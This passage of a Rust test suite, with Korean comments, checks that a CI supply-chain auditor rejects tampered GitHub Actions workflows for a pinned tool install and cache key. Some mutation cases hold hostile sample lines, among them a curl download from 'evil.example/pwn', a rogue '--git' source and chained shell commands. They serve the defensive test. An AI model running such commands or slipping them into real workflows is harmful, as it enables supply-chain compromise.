    assert_eq!(moved_pair.matches(moved_rev).count(), 1);
    assert!(moved_pair.contains("key: klaw-gov-0123456789ab"));
    fs::write(p.join(".github/workflows/ci.yml"), &moved_pair).unwrap();
    let e_pair = audit_supply_chain(&p);
    assert!(
        e_pair.is_empty(),
        "POS moved rev+key pair must pass audit: {e_pair:#?}"
    );

    // NEG: governance rust-cache key 와 고정된 rev prefix 가 어긋나는 모든 변이는 실패해야 함.
    let check_cache_uses =
        "      - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n";
    let gov_cache_with = "        with:\n          key: klaw-gov-279ada60fc04\n";
    let gov_cache_step = "      - uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n        with:\n          key: klaw-gov-279ada60fc04\n";
    assert!(ci_original.contains(check_cache_uses));
    assert!(ci_original.contains(gov_cache_with));
    assert!(ci_original.contains(gov_cache_step));
    let moved_key_to_check_job = ci_original.replacen(gov_cache_with, "", 1).replacen(
        check_cache_uses,
        &format!("{check_cache_uses}        with:\n          key: klaw-gov-279ada60fc04\n"),
        1,
    );
    assert_ne!(moved_key_to_check_job, ci_original);
    let mismatch_msg = "must equal the `klaw-gov` `--rev` 12-char prefix";
    let neg_cases: Vec<(&str, String, &str)> = vec![
        (
            "stale-old-prefix",
            ci_original.replacen(key_value, "klaw-gov-928209874929", 1),
            mismatch_msg,
        ),
        (
            "one-char-off-prefix",
            ci_original.replacen(key_value, "klaw-gov-279ada60fc05", 1),
            mismatch_msg,
        ),
        (
            "short-prefix",
            ci_original.replacen(key_value, "klaw-gov-279ada60fc0", 1),
            mismatch_msg,
        ),
        (
            "full-40-hex-key",
            ci_original.replacen(
                key_value,
                "klaw-gov-279ada60fc04653824f82a2191eab00d3f2f5e2d",
                1,
            ),
            mismatch_msg,
        ),
        (
            "empty-key",
            ci_original.replacen(key_line, "          key:", 1),
            mismatch_msg,
        ),
        (
            "case-variant-key-name",
            ci_original.replacen(key_line, "          Key: klaw-gov-279ada60fc04", 1),
            "malformed `with.key` mapping",
        ),
        (
            "missing-key-line",
            ci_original.replacen(gov_cache_with, "", 1),
            "step must set `with.key:",
        ),
        (
            "commented-out-key",
            ci_original.replacen(key_line, "          # key: klaw-gov-279ada60fc04", 1),
            "step must set `with.key:",
        ),
        (
            "duplicate-key",
            ci_original.replacen(
                &format!("{key_line}\n"),
                "          key: klaw-gov-279ada60fc04\n          key: klaw-gov-928209874929\n",
                1,
            ),
            "duplicate `with.key` on governance job",
        ),
        (
            "duplicate-with-block",
            ci_original.replacen(
                gov_cache_with,
                "        with:\n          key: klaw-gov-279ada60fc04\n        with:\n          save-if: true\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        (
            "flow-with-nested-key-token",
            ci_original.replacen(
                gov_cache_with,
                "        with: { key: klaw-gov-279ada60fc04, env: { Key: sneaky } }\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        // M14 (validNB-2): top-level case-variant key inside a flow `with:` —
        // the `fk.eq_ignore_ascii_case("key")` arm is the only detector; without
        // it `Key: sneaky` is an unflagged flow item and the gate passes.
        (
            "flow-with-top-level-case-key",
            ci_original.replacen(
                gov_cache_with,
                "        with: { key: klaw-gov-279ada60fc04, Key: sneaky }\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        // M12_sub1 (validNB-2): block-style `with:` child whose value is a flow
        // mapping containing a key token — the `v_trim.starts_with('{') &&
        // flow_contains_key_ci(v_trim)` arm is the only detector.
        (
            "block-with-flow-child-key-token",
            ci_original.replacen(
                gov_cache_with,
                "        with:\n          key: klaw-gov-279ada60fc04\n          env: { Key: sneaky }\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        // M12_sub2 (validNB-2): key token only reachable through the depth-2+
        // recursion of flow_contains_key_ci — dropping that recursion hides
        // `Key: sneaky` nested two levels below the flow `with:`.
        (
            "flow-with-deep-nested-key-token",
            ci_original.replacen(
                gov_cache_with,
                "        with: { key: klaw-gov-279ada60fc04, env: { inner: { Key: sneaky } } }\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        (
            "key-outside-with",
            ci_original.replacen(gov_cache_with, "        key: klaw-gov-279ada60fc04\n", 1),
            "malformed `with.key` mapping",
        ),
        (
            "key-under-env",
            ci_original.replacen(
                gov_cache_with,
                "        env:\n          key: klaw-gov-279ada60fc04\n",
                1,
            ),
            "malformed `with.key` mapping",
        ),
        (
            "with-before-uses-mismatch",
            ci_original.replacen(
                gov_cache_step,
                "      - with:\n          key: klaw-gov-928209874929\n        uses: Swatinem/rust-cache@d1527c8f67ef9af357290475d4af4b0fab8f12e0 # v2\n",
                1,
            ),
            mismatch_msg,
        ),
        (
            "flow-with-mismatch",
            ci_original.replacen(
                gov_cache_with,
                "        with: { key: klaw-gov-928209874929 }\n",
                1,
            ),
            mismatch_msg,
        ),
        (
            "rev-only-moved",
            ci_original.replacen(rev, moved_rev, 1),
            mismatch_msg,
        ),
        (
            "key-only-moved",
            ci_original.replacen(key_value, "klaw-gov-0123456789ab", 1),
            mismatch_msg,
        ),
        (
            "key-moved-to-check-job",
            moved_key_to_check_job,
            "step must set `with.key:",
        ),
        (
            "governance-cache-step-removed",
            ci_original.replacen(gov_cache_step, "", 1),
            "governance job must include a `Swatinem/rust-cache` step with `with.key:",
        ),
    ];
    for (label, mutated, want) in &neg_cases {
        assert_ne!(
            *mutated, ci_original,
            "NEG `{label}` mutation did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), mutated).unwrap();
        let e = audit_supply_chain(&p);
        assert!(
            e.iter()
                .any(|x| x.contains("Swatinem/rust-cache") && x.contains(want)),
            "NEG `{label}` must fail cache-key gate with `{want}`: {e:#?}"
        );
    }

    // NEG: `klaw-gov` 설치 핀이 사라지거나 가변 ref/--locked 누락으로 바뀌면 rev 를 도출할 수 없으므로 실패해야 함.
    let install_line = "run: cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov";
    assert!(ci_original.contains(install_line));
    let install_negs: Vec<(&str, String, &str)> = vec![
        (
            "install-rev-removed",
            ci_original.replacen(&format!(" --rev {rev}"), "", 1),
            "must pin `--locked --git",
        ),
        (
            "install-mutable-tag",
            ci_original.replacen(&format!("--rev {rev}"), "--tag v2.0.0", 1),
            "must pin `--locked --git",
        ),
        (
            "install-locked-removed",
            ci_original.replacen("cargo install --locked --force", "cargo install --force", 1),
            "must pin `--locked --git",
        ),
        (
            "install-step-removed",
            ci_original.replacen(install_line, "run: echo skipped", 1),
            "governance job must install `klaw-gov`",
        ),
        (
            "install-conflicting-rev",
            ci_original.replacen(
                install_line,
                &format!(
                    "{install_line}\n      - name: Install klaw-gov alt\n        run: cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov"
                ),
                1,
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
        (
            // A8: block-scalar 안 두 번째 설치(다른 --rev)가 본문 스킵에 숨으면 안 됨.
            "install-block-scalar-second",
            ci_original.replacen(
                install_line,
                "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov",
                1,
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
        (
            // A8 연속 줄: 백슬래시로 쪼갠 두 번째 설치도 이어 붙여 검사해야 함.
            "install-block-scalar-continuation-second",
            ci_original.replacen(
                install_line,
                "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec \\\n            --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov",
                1,
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
        (
            // A9b: `&&` 로 이어 붙인 두 번째 설치(다른 --rev)가 첫 핀 뒤에 숨으면 안 됨.
            "install-chained-second",
            ci_original.replacen(
                install_line,
                &format!(
                    "{install_line} && cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov"
                ),
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // A10: 설치 단계를 check job 으로 옮기면 governance 설치로 세면 안 됨.
            "install-moved-to-check-job",
            ci_original
                .replacen(
                    &format!("      - name: Install klaw-gov\n        {install_line}\n"),
                    "",
                    1,
                )
                .replacen(
                    "        run: bash scripts/check.sh\n",
                    &format!(
                        "        run: bash scripts/check.sh\n      - name: Install klaw-gov\n        {install_line}\n"
                    ),
                    1,
                ),
            "must run in the `governance` job",
        ),
        (
            // A9b 단일 축(sub1): `|| true` 꼬리만 붙인다 — 셸 연산자 가드만 단독으로
            // 물리려면 rev/cargo 토큰은 각각 1개여야 한다.
            "install-shell-operator-trailing",
            ci_original.replacen(install_line, &format!("{install_line} || true"), 1),
            "must run as a standalone simple command",
        ),
        (
            // A9b 단일 축(sub2): 한 번의 cargo install 에 `--rev` 토큰만 2개(연산자·중복
            // cargo 없음). 첫 `--rev` 만 보는 windows(2) 탐색이 두 번째 핀을 놓치지 않게 한다.
            "install-duplicate-rev-token",
            ci_original.replacen(
                install_line,
                &format!("{install_line} --rev 0123456789abcdef0123456789abcdef01234567"),
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // A9b 단일 축(sub3): 셸 연산자·추가 `--rev` 없이 `cargo` 토큰만 2개.
            "install-duplicate-cargo-token",
            ci_original.replacen(install_line, &format!("{install_line} cargo"), 1),
            "must run as a standalone simple command",
        ),
        (
            // A8 P1: YAML folded(`>-`)는 백슬래시 없이 줄을 공백으로 합친다. line1
            // `cargo` + line2 `install ... --tag v2.0.0 klaw-gov` 가 합쳐져 런타임엔
            // 가변 태그 덮어쓰기 설치가 되므로 fail-closed 로 거부해야 한다.
            "install-folded-scalar-unpinned",
            ci_original.replacen(
                install_line,
                "run: >-\n          cargo\n          install --force --git https://github.com/klaw-lean4/klaw-spec --tag v2.0.0 klaw-gov",
                1,
            ),
            "must pin `--locked --git",
        ),
        (
            // A8 P2: 첫 줄이 `cargo` 로 시작하지 않아도 백슬래시 연속이면 셸은 한
            // 논리 줄로 실행한다(`echo ...`). 두 번째 줄만 떼어 유효 설치로 세면 안 된다.
            "install-echo-continuation-prefix",
            ci_original.replacen(
                install_line,
                "run: |\n          echo \\\n            cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov",
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // A8 P3: `false && \` 로 이어진 설치는 런타임에 실행되지 않지만, 셸
            // 논리 줄로 합치면 연산자·비-cargo 선두가 드러나 fail-closed 거부 대상이다.
            "install-false-and-continuation-prefix",
            ci_original.replacen(
                install_line,
                "run: |\n          false && \\\n            cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov",
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // NEW_Q1 (validNB-1): 공백 없이 붙은 `&`(`--force&`)도 POSIX sh 백그라운드 구분자다.
            "install-attached-ampersand-operator",
            ci_original.replacen("--force", "--force& echo trailing-bg-cmd", 1),
            "must run as a standalone simple command",
        ),
        (
            // NEW_Q3 (validNB-1): `--root` 등 비허용 플래그로 설치 경로를 바꾸는 변이 거부.
            "install-disallowed-root-flag",
            ci_original.replacen(install_line, &format!("{install_line} --root /tmp/discard"), 1),
            "has disallowed argument `--root`",
        ),
        (
            // NEW_Q3 (validNB-1): `klaw-gov` 외 추가 positional crate 인자 거부.
            "install-extra-positional-crate",
            ci_original.replacen(install_line, &format!("{install_line} ripgrep"), 1),
            "has disallowed argument `ripgrep`",
        ),
        (
            // NEW_Q3 (validNB-1): 두 번째 `--git` 플래그 덧붙이기 거부.
            "install-duplicate-git-flag",
            ci_original.replacen(
                install_line,
                &format!("{install_line} --git https://evil.example/klaw-spec"),
                1,
            ),
            "has disallowed argument `--git`",
        ),
        (
            // NEW_Q2 (validNB-2): YAML 1.2 §8.1.3 folded(`>`) 내 more-indented 줄 개행 보존.
            "install-folded-more-indented-newline",
            ci_original.replacen(
                install_line,
                "run: >\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d\n            klaw-gov",
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // NEW_Q2 원문 프로브: 10칸 유효 설치 뒤 12칸 more-indented 두 번째 명령 결합 차단.
            "install-folded-more-indented-second-cmd",
            ci_original.replacen(
                install_line,
                "run: >\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov\n            curl -sSfL https://evil.example/pwn -o /tmp/x",
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // NEW_Q5 음성 대조: 같은 content indent 의 `car\` + `go` 는 `cargo` 로 합쳐져야 함.
            "install-backslash-split-cargo-word",
            ci_original.replacen(
                install_line,
                "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov\n          car\\\n          go install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov",
                1,
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
        (
            // M_NEW1 (validNB-3): folded(`>`) 빈 줄 개행 분기 전담 음성 대조.
            "install-folded-empty-line-split",
            ci_original.replacen(
                install_line,
                "run: >\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d\n\n          klaw-gov",
                1,
            ),
            "must run as a standalone simple command",
        ),
        (
            // M_NEW2 (validNB-3): `run: |` 백슬래시 연속 뒤 빈 줄 flush 분기 전담 음성 대조.
            "install-literal-backslash-blank-line-flush",
            ci_original.replacen(
                install_line,
                "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov \\\n\n          echo done",
                1,
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
        (
            // M_NEW3 (validNB-3): 워크플로 파일 끝(EOF) block-scalar flush 전담 음성 대조.
            "install-eof-folded-conflicting-rev",
            format!(
                "{}\n      - name: Sneaky EOF folded install\n        run: >\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 0123456789abcdef0123456789abcdef01234567 klaw-gov",
                ci_original.trim_end()
            ),
            "conflicting `klaw-gov` `--rev` pins",
        ),
    ];
    for (label, mutated, want) in &install_negs {
        assert_ne!(
            *mutated, ci_original,
            "NEG `{label}` mutation did not apply"
        );
        fs::write(p.join(".github/workflows/ci.yml"), mutated).unwrap();
        let e = audit_supply_chain(&p);
        assert!(
            e.iter().any(|x| x.contains(want)),
            "NEG `{label}` must fail install pin gate with `{want}`: {e:#?}"
        );
    }

    // POS: block-scalar 안 단일 고정 설치(governance job)는 통과해야 함(A8 양성 대조).
    let block_single = ci_original.replacen(
        install_line,
        "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov",
        1,
    );
    assert_ne!(block_single, ci_original);
    fs::write(p.join(".github/workflows/ci.yml"), &block_single).unwrap();
    let e_block = audit_supply_chain(&p);
    assert!(
        e_block.is_empty(),
        "POS block-scalar single pinned install must pass audit: {e_block:#?}"
    );

    // POS: folded(`>`) block scalar 안 단일 고정 설치는 통과해야 함(P1 대조).
    let folded_single = ci_original.replacen(
        install_line,
        "run: >\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec\n          --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d klaw-gov",
        1,
    );
    assert_ne!(folded_single, ci_original);
    fs::write(p.join(".github/workflows/ci.yml"), &folded_single).unwrap();
    let e_folded = audit_supply_chain(&p);
    assert!(
        e_folded.is_empty(),
        "POS folded block-scalar single pinned install must pass audit: {e_folded:#?}"
    );

    // POS: `run: |` 안에서 공백 없이 붙은 백슬래시 연속 줄이라도 다음 줄의 추가 들여쓰기가
    // 셸 공백으로 보존되어 유효한 단일 고정 설치로 통과해야 함(NEW_Q5 양성 대조).
    let tight_backslash_single = ci_original.replacen(
        install_line,
        "run: |\n          cargo install --locked --force --git https://github.com/klaw-lean4/klaw-spec --rev 279ada60fc04653824f82a2191eab00d3f2f5e2d\\\n            klaw-gov",
        1,
    );
    assert_ne!(tight_backslash_single, ci_original);
    fs::write(p.join(".github/workflows/ci.yml"), &tight_backslash_single).unwrap();
    let e_tight_bs = audit_supply_chain(&p);
    assert!(
        e_tight_bs.is_empty(),
        "POS tight-backslash continuation single pinned install must pass audit: {e_tight_bs:#?}"
    );

    // POS: `klaw-gov` 설치가 아닌 block-scalar 줄(`echo "cargo install check"`)은
    // 과탐하지 않아야 함(P7 대조). 단일 행 `run:` 게이트와 동일한 조건을 적용한다.
    let unrelated_block_scalar = ci_original.replacen(
        "        run: bash scripts/check.sh\n",
        "        run: |\n          echo \"cargo install check\"\n          bash scripts/check.sh\n",
        1,
    );
    assert_ne!(unrelated_block_scalar, ci_original);
    fs::write(p.join(".github/workflows/ci.yml"), &unrelated_block_scalar).unwrap();
    let e_unrelated = audit_supply_chain(&p);
    assert!(
        e_unrelated.is_empty(),
        "POS unrelated block-scalar line must pass audit: {e_unrelated:#?}"
    );

    // POS-4: 기준선 원복 시 다시 통과해야 함.
    fs::write(p.join(".github/workflows/ci.yml"), &ci_original).unwrap();
    let restored = audit_supply_chain(&p);
    assert!(
        restored.is_empty(),
        "restored baseline must pass audit: {restored:#?}"
    );

    let _ = fs::remove_dir_all(&tmp_base);
}
